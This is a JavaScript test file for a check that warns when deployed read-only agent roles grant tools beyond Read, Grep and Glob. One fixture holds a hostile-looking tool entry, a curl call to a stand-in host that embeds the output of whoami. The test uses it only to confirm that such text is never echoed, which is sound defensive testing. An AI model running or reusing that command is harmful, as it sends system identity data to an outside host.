'use strict';
// Run: node app/read-only-roles.test.js
//
// #524: the line main shows when a read-only role's deployed tool list differs from the expected
// one, and a pin on the repo's own role files, so a change to either side changes this test too.

const fs = require('fs');
const path = require('path');
const { READ_ONLY_TOOLS, READ_ONLY_ROLES, readOnlyToolsDrift } = require('./read-only-roles');
const { parseRoleFrontmatter } = require('./role-frontmatter');

let passed = 0, failed = 0;
function assert(cond, label) {
  if (cond) { process.stdout.write('  ✓ ' + label + '\n'); passed++; }
  else { process.stderr.write('  x FAIL: ' + label + '\n'); failed++; }
}
function section(t) { process.stdout.write('\n' + t + '\n'); }

const FIX = 'Run scripts/sync-roles.ps1 to redeploy the role files.';

section('the expected lists');
assert(READ_ONLY_TOOLS.join(',') === 'Read,Grep,Glob' && Object.isFrozen(READ_ONLY_TOOLS), 'read-only tools are Read, Grep, Glob (frozen)');
assert(READ_ONLY_ROLES.join(',') === 'reviewer,codebase-scout' && Object.isFrozen(READ_ONLY_ROLES), 'read-only roles are reviewer and codebase-scout (frozen)');
for (const role of READ_ONLY_ROLES) {
  const text = fs.readFileSync(path.join(__dirname, '..', 'agent-roles', role + '.md'), 'utf8');
  const parsed = parseRoleFrontmatter(text);
  assert(parsed.ok && parsed.toolsDeclared && parsed.tools.join(',') === READ_ONLY_TOOLS.join(','),
    `agent-roles/${role}.md grants exactly ${READ_ONLY_TOOLS.join(', ')}`);
  assert(readOnlyToolsDrift(role, parsed.tools) === null, `the repo copy of ${role} gives no line`);
}

section('a matching deployed file');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob']) === null, 'the same three tools: no line');
assert(readOnlyToolsDrift('codebase-scout', ['Glob', 'Read', 'Grep']) === null, 'the same three in another order: no line');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob', 'Read']) === null, 'a repeated tool: no line');

section('an extra tool');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob', 'Edit']) ===
  `role tools differ [reviewer]: the deployed reviewer file grants Edit beyond Read, Grep, Glob, so this pane is not read-only. ${FIX}`,
  'Edit added: one line naming it and the fix');
assert(readOnlyToolsDrift('reviewer', ['Read(/**)', 'Grep', 'Glob']) ===
  `role tools differ [reviewer]: the deployed reviewer file grants 1 other entry beyond Read, Grep, Glob, so this pane is not read-only and lacks Read. ${FIX}`,
  'a scoped rule in place of a tool counts as different, and is not echoed');
{
  const hostile = 'Bash(curl https://example.invalid/$(whoami))';
  const line = readOnlyToolsDrift('codebase-scout', ['Read', 'Grep', 'Glob', hostile, 'x'.repeat(200)]);
  assert(line.indexOf('example.invalid') === -1 && line.indexOf('whoami') === -1 && line.indexOf('xxxx') === -1
    && /grants 2 other entries beyond/.test(line), 'tool text that is not a plain name is counted, never echoed');
  const many = Array.from({ length: 12 }, (_, i) => 'Tool' + i);
  const capped = readOnlyToolsDrift('reviewer', ['Read', 'Grep', 'Glob'].concat(many));
  assert(/grants Tool0, Tool1, Tool2, Tool3, Tool4, Tool5, Tool6, Tool7, 4 other entries beyond/.test(capped),
    'at most 8 names, then a count');
}

section('a missing tool');
assert(readOnlyToolsDrift('codebase-scout', ['Read', 'Glob']) ===
  `role tools differ [codebase-scout]: the deployed codebase-scout file lacks Grep. ${FIX}`, 'Grep missing: named');
assert(readOnlyToolsDrift('reviewer', ['Read', 'Bash']) ===
  `role tools differ [reviewer]: the deployed reviewer file grants Bash beyond Read, Grep, Glob, so this pane is not read-only and lacks Grep, Glob. ${FIX}`,
  'both an extra and missing tools: one line names both');

section('a file whose tools could not be read');
for (const tools of [undefined, null, 'Read, Grep, Glob']) {
  assert(readOnlyToolsDrift('reviewer', tools) ===
    `role tools differ [reviewer]: Mako couldn't read the deployed reviewer file's tools, so this pane may not be read-only. ${FIX}`,
    `tools ${JSON.stringify(tools)}: the line says so`);
}

section('other roles');
for (const role of ['builder', 'web-scout', 'operator', 'page-reader', 'Reviewer', '', undefined]) {
  assert(readOnlyToolsDrift(role, ['Read', 'Edit', 'Bash']) === null, `${JSON.stringify(role)}: no line`);
}

section('main wires it into the pty-start authority');
{
  const src = fs.readFileSync(path.join(__dirname, 'main.js'), 'utf8');
  const start = src.indexOf('const ptyStartAuthority = createPtyStartAuthority({');
  const end = src.indexOf('logRefusal:', start);
  const construction = start === -1 ? '' : src.slice(start, end);
  assert(construction.indexOf('checkRoleTools: (role, tools) => readOnlyToolsDrift(role, tools),') !== -1,
    'the authority gets readOnlyToolsDrift as checkRoleTools');
  assert(/const \{ readOnlyToolsDrift \} = require\('\.\/read-only-roles'\);/.test(src), 'main requires the module');
}

process.stdout.write(`\nread-only-roles: ${passed} passed, ${failed} failed\n`);
process.exitCode = failed ? 1 : 0;
